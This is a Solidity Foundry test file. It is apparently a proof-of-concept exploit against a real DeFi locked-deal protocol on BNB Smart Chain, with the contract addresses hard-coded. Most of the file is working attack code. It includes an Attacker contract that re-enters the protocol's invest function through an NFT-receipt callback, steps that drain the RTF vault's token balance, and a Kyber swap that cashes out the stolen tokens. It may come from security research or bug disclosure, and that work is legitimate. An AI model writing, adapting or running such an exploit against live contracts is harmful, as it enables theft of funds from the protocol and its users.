// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;
import "forge-std/Test.sol";

interface IERC20 { function balanceOf(address) external view returns (uint256); function approve(address,uint256) external returns (bool); function transfer(address,uint256) external returns (bool); function decimals() external view returns (uint8); }
interface WBNB9 is IERC20 { function deposit() external payable; }
interface ILDN { function safeTransferFrom(address,address,uint256,bytes calldata) external; function ownerOf(uint256) external view returns(address); function totalSupply() external view returns(uint256); function poolIdToProvider(uint256) external view returns(address); }
interface IVM { function nonces(address) external view returns(uint256); }
interface IDisp {
  struct Builder { address simpleProvider; uint256[] params; }
  struct MessageStruct { uint256 poolId; address receiver; uint256 validUntil; Builder[] data; }
  function createNewPool(address[] calldata,uint256[] calldata,bytes calldata) external returns(uint256);
  function dispenseLock(MessageStruct calldata,bytes calldata) external;
  function poolIdToAmount(uint256) external view returns(uint256);
  function MESSAGE_TYPEHASH() external view returns(bytes32);
  function BUILDER_TYPEHASH() external view returns(bytes32);
}
interface IInvest { function invest(uint256,uint256,uint256,bytes calldata) external; function INVEST_TYPEHASH() external view returns(bytes32); function getNonce(uint256,address) external view returns(uint256); }
interface IV2Router { function swapExactETHForTokens(uint,address[] calldata,address,uint) external payable returns(uint[] memory); }
interface IV3Router { struct ExactInputSingleParams { address tokenIn; address tokenOut; uint24 fee; address recipient; uint256 deadline; uint256 amountIn; uint256 amountOutMinimum; uint160 sqrtPriceLimitX96; } function exactInputSingle(ExactInputSingleParams calldata) external payable returns(uint256); }

contract Attacker {
  address constant LDN=0x3d2C83bbBbfB54087d46B80585253077509c21AE;
  address constant INV=0x80E7DCA0B053D044B0ff477C48e891B0aF01d545;
  address public owner; bool public armed; bool public didInvest; uint256 public targetPool; uint256 public investAmount; uint256 public validUntil; bytes public investSig;
  constructor(){owner=msg.sender;}
  function arm(uint256 p,uint256 a,uint256 vu,bytes calldata s) external { require(msg.sender==owner); targetPool=p;investAmount=a;validUntil=vu;investSig=s;armed=true; }
  function onERC721Received(address,address,uint256,bytes calldata) external returns(bytes4){ if(armed&&!didInvest){didInvest=true; IInvest(INV).invest(targetPool,investAmount,validUntil,investSig);} return bytes4(0x150b7a02); }
  function approve(address t,address s,uint256 a) external { require(msg.sender==owner); IERC20(t).approve(s,a); }
  function withdrawLoot(uint256 id) external { require(msg.sender==owner); ILDN(LDN).safeTransferFrom(address(this),LDN,id,""); }
  function sweep(address t,address to) external { require(msg.sender==owner); IERC20(t).transfer(to,IERC20(t).balanceOf(address(this))); }
}

contract FreshPoolzTest is Test {
  address constant LDN=0x3d2C83bbBbfB54087d46B80585253077509c21AE;
  address constant VM=0xd82C03Bd0543b567C9CeC7B822373be2B167f00F;
  address constant DISP=0x93441BF11A3Cc2352253013990d68F5A2b1EC3ed;
  address constant INV=0x80E7DCA0B053D044B0ff477C48e891B0aF01d545;
  address constant VON=0xa4c3497b57C8b6D510F3707A1e9694fD791f45FB;
  address constant RTF=0xa89e2871A850E0e6fD8F0018eC1fc62FA75440d4;
  address constant USDT=0x55d398326f99059fF775485246999027B3197955;
  address constant WBNB=0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c;
  address constant ROUTERV2=0x10ED43C718714eb63d5aA57B78B54704E256024E;
  address constant ROUTERV3=0x1b81D678ffb9C0263b24A97847620C99d213eB14;
  address constant RTF_VAULT=0x21b091792BA7c1c5dF63A49EC90b16aCE277b3Ed;
  address constant VON_VAULT=0x775998A45DF645DcA1a302231798E887BB4D9429;
  address constant KYBER=0x6131B5fae19EA4f9D964eAc0408E4408b66337b5;
  uint256 pk=0x7f15C3B9A84E2d6F1B0C9e4a2D7f8B6c3a1E5D9f2b7c4a8e1d6f3b9c2a5e7d41;
  address alice;
  function setUp() public {
    vm.createSelectFork("https://bsc-rpc.publicnode.com", 141291685);
    alice=vm.addr(pk); vm.deal(alice,0.01 ether);
  }
  function eip712Domain(string memory name,string memory version,address verifying) internal view returns(bytes32){ return keccak256(abi.encode(keccak256("EIP712Domain(string name,string version,uint256 chainId,address verifyingContract)"),keccak256(bytes(name)),keccak256(bytes(version)),block.chainid,verifying)); }
  function sign(uint256 k,bytes32 d) internal pure returns(bytes memory){ (uint8 v,bytes32 r,bytes32 s)=vm.sign(k,d); return abi.encodePacked(r,s,v); }
  function vaultDepositSig(uint256 k,address token,uint256 amount,uint256 nonce) internal pure returns(bytes memory){ bytes32 inner=keccak256(abi.encodePacked(token,amount,nonce)); return sign(k,keccak256(abi.encodePacked("\x19Ethereum Signed Message:\n32",inner))); }
  function dispenserSig(uint256 k,uint256 poolId,address receiver,uint256 validUntil,address sp,uint256[] memory params) internal view returns(bytes memory){
    bytes32 bh=keccak256(abi.encode(IDisp(DISP).BUILDER_TYPEHASH(),sp,keccak256(abi.encodePacked(params))));
    bytes32 buildersHash=keccak256(abi.encodePacked(bh));
    bytes memory data=abi.encodePacked(IDisp(DISP).MESSAGE_TYPEHASH(),poolId,abi.encode(receiver),validUntil,buildersHash);
    return sign(k,keccak256(abi.encodePacked("\x19\x01",eip712Domain("DispenserProvider","1",DISP),keccak256(data))));
  }
  function investSig(uint256 k,uint256 poolId,address user,uint256 amount,uint256 validUntil,uint256 nonce) internal view returns(bytes memory){
    bytes memory data=abi.encodePacked(IInvest(INV).INVEST_TYPEHASH(),abi.encode(poolId,user,amount,validUntil,nonce));
    return sign(k,keccak256(abi.encodePacked("\x19\x01",eip712Domain("InvestProvider","1",INV),keccak256(data))));
  }
  function acquire(address to) internal returns(uint256 vonBought,uint256 usdtSpent,uint256 rtfBought,uint256 bnbSpent) {
    uint256 L=IERC20(RTF).balanceOf(RTF_VAULT);
    // actually call pair
    (uint112 r0,uint112 r1,)=IV2Pair(0xa860A936ab8FaE92b51AFE8c5B988E5a4dE11679).getReserves();
    uint256 resVON=r0; uint256 resWBNB=r1; // token0=VON token1=WBNB
    uint256 out=2*L;
    uint256 bnbIn=((resWBNB*out*1000)/((resVON-out)*997))+1;
    address[] memory path=new address[](2); path[0]=WBNB; path[1]=VON;
    vm.startPrank(alice);
    uint256[] memory amts=IV2Router(ROUTERV2).swapExactETHForTokens{value:bnbIn}(0,path,to,block.timestamp);
    vonBought=amts[1];
    // acquire small USDT with BNB then swap USDT->RTF via V3 pool
    uint256 bnbForUsdt=0.00002 ether;
    address[] memory path2=new address[](2); path2[0]=WBNB; path2[1]=USDT;
    uint256[] memory amts2=IV2Router(ROUTERV2).swapExactETHForTokens{value:bnbForUsdt}(0,path2,to,block.timestamp);
    uint256 usdtBal=amts2[1];
    uint256 usdtIn=usdtBal<1e14?usdtBal:1e14;
    IERC20(USDT).approve(ROUTERV3,type(uint256).max);
    uint256 beforeRtf=IERC20(RTF).balanceOf(to);
    IV3Router(ROUTERV3).exactInputSingle(IV3Router.ExactInputSingleParams({tokenIn:USDT,tokenOut:RTF,fee:2500,recipient:to,deadline:block.timestamp,amountIn:usdtIn,amountOutMinimum:0,sqrtPriceLimitX96:0}));
    rtfBought=IERC20(RTF).balanceOf(to)-beforeRtf;
    vm.stopPrank();
    bnbSpent=bnbIn+bnbForUsdt; usdtSpent=usdtIn;
  }
  function exploit(bool armIt) internal returns(uint256 P1,uint256 L,uint256 gasUsed) {
    uint256 g0=gasleft();
    L=IERC20(RTF).balanceOf(RTF_VAULT);
    uint256 vonBal=IERC20(VON).balanceOf(alice); uint256 rtfBal=IERC20(RTF).balanceOf(alice);
    require(vonBal>=2*L,"not enough VON"); require(rtfBal>=1,"need 1 wei RTF seed");
    vm.startPrank(alice);
    IERC20(VON).approve(VM,type(uint256).max); IERC20(RTF).approve(VM,type(uint256).max);
    Attacker attacker=new Attacker();
    IERC20(VON).transfer(address(attacker),L);
    attacker.approve(VON,INV,type(uint256).max);
    uint256 validUntil=block.timestamp+1 days;
    uint256 nonce0=IVM(VM).nonces(alice);
    address[] memory addrsT=new address[](2); addrsT[0]=alice; addrsT[1]=VON;
    uint256[] memory paramsT=new uint256[](1); paramsT[0]=L;
    uint256 dT=IDisp(DISP).createNewPool(addrsT,paramsT,vaultDepositSig(pk,VON,L,nonce0));
    uint256[] memory invParams=new uint256[](2); invParams[0]=L; invParams[1]=L;
    IDisp.Builder[] memory builders=new IDisp.Builder[](1); builders[0]=IDisp.Builder({simpleProvider:INV,params:invParams});
    IDisp.MessageStruct memory msg1=IDisp.MessageStruct({poolId:dT,receiver:alice,validUntil:validUntil,data:builders});
    IDisp(DISP).dispenseLock(msg1,dispenserSig(pk,dT,alice,validUntil,INV,invParams));
    uint256 S=ILDN(LDN).totalSupply()-1;
    require(S==dT+1,"S");
    uint256 nonce1=IVM(VM).nonces(alice);
    address[] memory addrsU=new address[](2); addrsU[0]=address(attacker); addrsU[1]=RTF;
    uint256[] memory paramsU=new uint256[](1); paramsU[0]=1;
    uint256 dU=IDisp(DISP).createNewPool(addrsU,paramsU,vaultDepositSig(pk,RTF,1,nonce1));
    require(dU==S+1,"dU");
    uint256 P=ILDN(LDN).totalSupply();
    if(armIt){ uint256 inonce=IInvest(INV).getNonce(P,address(attacker)); attacker.arm(P,L,validUntil,investSig(pk,P,address(attacker),L,validUntil,inonce)); }
    ILDN(LDN).safeTransferFrom(alice,LDN,S,abi.encode(uint256(1e21),alice));
    P1=P+1;
    vm.stopPrank();
    gasUsed=g0-gasleft();
  }
  function test_fresh_exploit_and_kyber_exit() public {
    emit log_named_uint("fork block",block.number);
    uint256 L=IERC20(RTF).balanceOf(RTF_VAULT);
    emit log_named_uint("RTF vault before",L);
    (uint256 vonBought,uint256 usdtSpent,uint256 rtfBought,uint256 bnbSpent)=acquire(alice);
    emit log_named_uint("BNB spent wei",bnbSpent);
    emit log_named_uint("VON bought",vonBought);
    emit log_named_uint("USDT spent for RTF seed",usdtSpent);
    emit log_named_uint("RTF seed bought",rtfBought);
    (uint256 P1,,uint256 gasExploit)=exploit(true);
    emit log_named_uint("exploit phase gas",gasExploit);
    // actually P1 owner is attacker; withdraw:
    // get attacker address from pool owner
    address ownerP1=ILDN(LDN).ownerOf(P1);
    emit log_named_address("P1 owner",ownerP1);
    require(ownerP1!=alice,"ownerP1");
    // attacker contract withdrawLoot called by alice (owner of attacker is alice)
    uint256 vaultBeforeWithdraw=IERC20(RTF).balanceOf(RTF_VAULT);
    require(vaultBeforeWithdraw==L+1,"vault after split");
    vm.prank(alice); Attacker(ownerP1).withdrawLoot(P1);
    uint256 rtfInAttacker=IERC20(RTF).balanceOf(ownerP1);
    emit log_named_uint("attacker RTF after withdraw",rtfInAttacker);
    require(rtfInAttacker==L,"attacker RTF");
    vm.prank(alice); Attacker(ownerP1).sweep(RTF,alice);
    uint256 rt = IERC20(RTF).balanceOf(alice);
    emit log_named_uint("alice RTF after sweep",rt);
    emit log_named_uint("RTF vault after",IERC20(RTF).balanceOf(RTF_VAULT));
    // Kyber exit using fresh build generated for alice
    string memory js=vm.readFile("kyber_build_alice.json");
    bytes memory cd=vm.parseJsonBytes(js,".data.data");
    // build was for exactly L; alice may have 1e14 extra from seed (rtfBought) > L, that's fine
    uint256 usdtBefore=IERC20(USDT).balanceOf(alice);
    vm.startPrank(alice);
    IERC20(RTF).approve(KYBER,type(uint256).max);
    (bool ok,bytes memory ret)=KYBER.call(cd);
    if(!ok){ emit log_named_bytes("kyber revert",ret); }
    require(ok,"kyber swap failed");
    vm.stopPrank();
    uint256 usdtAfter=IERC20(USDT).balanceOf(alice);
    emit log_named_uint("USDT gained",usdtAfter-usdtBefore);
    emit log_named_uint("USDT final",usdtAfter);
    emit log_named_uint("RTF leftover",IERC20(RTF).balanceOf(alice));
    emit log_string("SUCCESS fresh exploit and exit");
  }
  function test_negative_control_no_reentrant_invest() public {
    uint256 L=IERC20(RTF).balanceOf(RTF_VAULT);
    (,,uint256 rtfBought,)=acquire(alice);
    require(rtfBought>=1,"seed");
    (uint256 P1,,)=exploit(false);
    address ownerP1=ILDN(LDN).ownerOf(P1);
    uint256 vaultBefore=IERC20(RTF).balanceOf(RTF_VAULT);
    require(vaultBefore==L+1,"vault seeded");
    // withdraw without dispenser credit: should yield no RTF
    vm.prank(alice); Attacker(ownerP1).withdrawLoot(P1);
    require(IERC20(RTF).balanceOf(RTF_VAULT)==vaultBefore,"vault unchanged");
    require(IERC20(RTF).balanceOf(ownerP1)==0,"no payout");
    emit log_string("NEGATIVE CONTROL PASS: no reentrant invest => zero RTF payout, vault unchanged");
  }
}
interface IV2Pair { function getReserves() external view returns(uint112,uint112,uint32); }
interface IUniPair { function getReserves() external view returns(uint112,uint112,uint32); }
